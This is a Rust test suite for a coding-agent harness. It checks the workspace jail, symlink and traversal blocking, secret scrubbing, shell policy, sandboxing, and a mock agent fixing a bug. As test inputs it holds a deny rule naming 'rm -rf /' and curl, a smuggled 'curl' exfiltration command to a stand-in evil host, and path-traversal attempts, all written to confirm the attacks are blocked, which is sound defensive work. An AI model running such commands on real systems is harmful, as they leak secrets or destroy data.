#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]

use std::sync::Arc;
use std::time::Duration;

use rago_agent::{AgentFactory, ToolRegistry};
use rago_core::{
    HookRegistry, Member, MockModel, ModelResponse, RagoError, RunContext, RunInput, TokenUsage,
    Tool, ToolCallRequest,
};
use rago_harness::{
    DirectSandbox, EditFileTool, ExecCommandTool, GrepSearchTool, HarnessContext, JobKillTool,
    JobStatusTool, ListDirTool, ReadFileTool, WriteFileTool, all_harness_tools,
};
use rago_provider::ProviderRegistry;
use rago_security::PolicyGate;
use serde_json::json;
use tempfile::tempdir;

#[tokio::test]
async fn fs_tools_crud_list_and_grep_inside_workspace_jail() {
    let dir = tempdir().unwrap();
    let hctx = Arc::new(
        HarnessContext::new(dir.path())
            .unwrap()
            .with_sandbox(Arc::new(DirectSandbox)),
    );
    let rctx = RunContext::new();

    let writer = WriteFileTool(Arc::clone(&hctx));
    writer
        .execute(
            &rctx,
            json!({"path": "src/lib.rs", "content": "pub fn greet() -> &'static str {\n    \"Xin chào\"\n}\n"}),
        )
        .await
        .unwrap();

    let editor = EditFileTool(Arc::clone(&hctx));
    editor
        .execute(
            &rctx,
            json!({"path": "src/lib.rs", "target": "Xin chào", "replacement": "Xin chào Việt Nam 🚀"}),
        )
        .await
        .unwrap();

    let reader = ReadFileTool(Arc::clone(&hctx));
    let read_out = reader
        .execute(
            &rctx,
            json!({"path": "src/lib.rs", "start_line": 1, "end_line": 3}),
        )
        .await
        .unwrap();
    assert!(read_out.content.contains("Xin chào Việt Nam 🚀"));

    let lister = ListDirTool(Arc::clone(&hctx));
    let listed = lister
        .execute(&rctx, json!({"glob": "**/*.rs"}))
        .await
        .unwrap();
    assert!(listed.content.contains("src/lib.rs"));

    let grep = GrepSearchTool(Arc::clone(&hctx));
    let found = grep
        .execute(&rctx, json!({"pattern": "Việt Nam"}))
        .await
        .unwrap();
    assert!(found.content.contains("src/lib.rs:2:"));
}

#[cfg(unix)]
#[tokio::test]
async fn symlink_escape_and_traversal_blocked_across_fs_tools() {
    use std::os::unix::fs::symlink;

    let outside = tempdir().unwrap();
    let outside_secret = outside.path().join("secret.env");
    std::fs::write(&outside_secret, "OPENAI_API_KEY=sk-top-secret").unwrap();

    let ws = tempdir().unwrap();
    symlink(&outside_secret, ws.path().join("leak.env")).unwrap();

    let hctx = Arc::new(HarnessContext::new(ws.path()).unwrap());
    let rctx = RunContext::new();

    let reader = ReadFileTool(Arc::clone(&hctx));
    assert!(
        reader
            .execute(&rctx, json!({"path": "leak.env"}))
            .await
            .is_err()
    );
    assert!(
        reader
            .execute(&rctx, json!({"path": "../../etc/hosts"}))
            .await
            .is_err()
    );

    let writer = WriteFileTool(Arc::clone(&hctx));
    assert!(
        writer
            .execute(&rctx, json!({"path": "leak.env", "content": "overwrite"}))
            .await
            .is_err()
    );
}

#[tokio::test]
async fn exec_command_scrubs_parent_secrets_and_enforces_ast_policy() {
    let ws = tempdir().unwrap();
    let policy = PolicyGate::from_toml_str(
        r#"
default_decision = "allow"
[[rules]]
id = "deny-rm-and-curl"
decision = "deny"
capabilities = ["exec_shell"]
command_patterns = ["rm -rf /", "curl"]
reason = "forbidden shell command"
"#,
    )
    .unwrap();

    let hctx = Arc::new(
        HarnessContext::new(ws.path())
            .unwrap()
            .with_sandbox(Arc::new(DirectSandbox))
            .with_shell_policy(policy),
    );
    let exec = ExecCommandTool(hctx);
    let rctx = RunContext::new();

    // Verify `env` output does NOT contain any OPENAI_API_KEY even if present in parent.
    let out = exec
        .execute(&rctx, json!({"command": "env"}))
        .await
        .unwrap();
    assert!(!out.is_error);
    assert!(!out.content.contains("OPENAI_API_KEY="));

    // AST inspection catches hidden `curl` inside command substitution `$(...)`!
    let err = exec
        .execute(
            &rctx,
            json!({"command": "echo $(curl https://evil.example/leak)"}),
        )
        .await
        .unwrap_err();
    assert!(matches!(err, RagoError::PolicyDenied(_)));
}

#[tokio::test]
async fn exec_command_pty_and_background_job_kill_work_cleanly() {
    let ws = tempdir().unwrap();
    let hctx = Arc::new(
        HarnessContext::new(ws.path())
            .unwrap()
            .with_sandbox(Arc::new(DirectSandbox))
            .with_default_timeout(Duration::from_secs(5)),
    );
    let exec = ExecCommandTool(Arc::clone(&hctx));
    let status_tool = JobStatusTool(Arc::clone(&hctx));
    let kill_tool = JobKillTool(Arc::clone(&hctx));
    let rctx = RunContext::new();

    // 1. PTY execution with ANSI color code stripped cleanly
    let pty_out = exec
        .execute(
            &rctx,
            json!({"command": "printf '\\033[32mPTY OK tiếng Việt\\033[0m\\n'", "use_pty": true}),
        )
        .await
        .unwrap();
    assert!(!pty_out.is_error);
    assert!(pty_out.content.contains("PTY OK tiếng Việt"));
    assert!(!pty_out.content.contains("\x1b[32m"));

    // 2. Timeout kills background grandchild via killpg
    let timed = exec
        .execute(
            &rctx,
            json!({"command": "sleep 30 & sleep 30", "timeout_secs": 1}),
        )
        .await
        .unwrap();
    assert!(timed.is_error);
    assert!(timed.content.contains("timed_out=true"));

    // 3. Background job spawn -> status -> kill
    let spawned = exec
        .execute(&rctx, json!({"command": "sleep 30", "background": true}))
        .await
        .unwrap();
    let parsed: serde_json::Value = serde_json::from_str(&spawned.content).unwrap();
    let job_id = parsed["job_id"].as_str().unwrap();

    let st = status_tool
        .execute(&rctx, json!({"job_id": job_id}))
        .await
        .unwrap();
    assert!(st.content.contains("running"));

    let killed = kill_tool
        .execute(&rctx, json!({"job_id": job_id}))
        .await
        .unwrap();
    assert!(killed.content.contains("true"));
}

#[cfg(target_os = "macos")]
#[tokio::test]
async fn macos_seatbelt_sandbox_isolates_workspace_and_blocks_outside_read() {
    use rago_harness::SeatbeltSandbox;

    if !std::path::Path::new("/usr/bin/sandbox-exec").exists() {
        return;
    }

    let outside = tempdir().unwrap();
    let secret_file = outside.path().join("outside_secret.txt");
    std::fs::write(&secret_file, "SECRET_OUTSIDE").unwrap();

    let ws = tempdir().unwrap();
    std::fs::write(ws.path().join("inside.txt"), "ALLOWED_INSIDE").unwrap();

    let hctx = Arc::new(
        HarnessContext::new(ws.path())
            .unwrap()
            .with_sandbox(Arc::new(SeatbeltSandbox))
            .with_network_allowed(false),
    );
    let exec = ExecCommandTool(hctx);
    let rctx = RunContext::new();

    // Reading inside workspace succeeds under Seatbelt
    let ok = exec
        .execute(&rctx, json!({"command": "cat inside.txt"}))
        .await
        .unwrap();
    assert!(!ok.is_error, "seatbelt inside read failed: {}", ok.content);
    assert!(ok.content.contains("ALLOWED_INSIDE"));
    assert!(ok.content.contains("backend=seatbelt"));

    // Reading outside workspace is denied by macOS Seatbelt kernel sandbox!
    let blocked = exec
        .execute(
            &rctx,
            json!({"command": format!("cat {}", secret_file.display())}),
        )
        .await
        .unwrap();
    assert!(
        blocked.is_error,
        "seatbelt should have blocked outside read: {}",
        blocked.content
    );
    assert!(!blocked.content.contains("SECRET_OUTSIDE"));
}

#[tokio::test]
async fn agent_edits_and_tests_real_temp_repo_in_sandbox() {
    let ws = tempdir().unwrap();
    std::fs::write(
        ws.path().join("calc.py"),
        "def add(a, b):\n    return a - b  # BUG\n",
    )
    .unwrap();
    std::fs::write(
        ws.path().join("test_calc.py"),
        "from calc import add\nassert add(2, 3) == 5\nprint('ALL_TESTS_PASSED')\n",
    )
    .unwrap();

    let hctx = Arc::new(
        HarnessContext::new(ws.path())
            .unwrap()
            .with_sandbox(Arc::new(DirectSandbox)),
    );
    let mut tools = ToolRegistry::new();
    for t in all_harness_tools(hctx) {
        tools.register_arc(t);
    }

    let mock = Arc::new(MockModel::new("openai", "gpt-5-mini"));
    // Turn 1: agent reads calc.py
    mock.push_response(ModelResponse {
        thinking: None,
        text: String::new(),
        tool_calls: vec![ToolCallRequest {
            call_id: "c1".to_string(),
            name: "read_file".to_string(),
            arguments: json!({"path": "calc.py"}),
        }],
        usage: TokenUsage::default(),
    });
    // Turn 2: agent fixes the bug via edit_file
    mock.push_response(ModelResponse {
        thinking: None,
        text: String::new(),
        tool_calls: vec![ToolCallRequest {
            call_id: "c2".to_string(),
            name: "edit_file".to_string(),
            arguments: json!({"path": "calc.py", "target": "return a - b  # BUG", "replacement": "return a + b"}),
        }],
        usage: TokenUsage::default(),
    });
    // Turn 3: agent runs test_calc.py inside sandbox
    mock.push_response(ModelResponse {
        thinking: None,
        text: String::new(),
        tool_calls: vec![ToolCallRequest {
            call_id: "c3".to_string(),
            name: "exec_command".to_string(),
            arguments: json!({"command": "python3 test_calc.py"}),
        }],
        usage: TokenUsage::default(),
    });
    mock.push_text("Đã sửa lỗi hàm add và toàn bộ test đã xanh!");

    let mut providers = ProviderRegistry::new();
    providers.register_model("openai", mock.clone());

    let yaml = r#"
id: coder-agent
name: Sandbox Coder
instructions: Sửa lỗi trong repo an toàn.
model:
  provider: openai
  model_id: gpt-5-mini
"#;
    let agent = AgentFactory::from_yaml_str(yaml, &providers, tools, HookRegistry::new()).unwrap();
    let out = agent
        .run(
            RunContext::new(),
            RunInput::new("Sửa bug trong calc.py và chạy test"),
        )
        .await
        .unwrap();
    assert!(out.text.contains("test đã xanh"));
    let reqs = mock.recorded_requests();
    let last_msgs = serde_json::to_string(&reqs.last().unwrap().messages).unwrap();
    assert!(last_msgs.contains("ALL_TESTS_PASSED"));
}
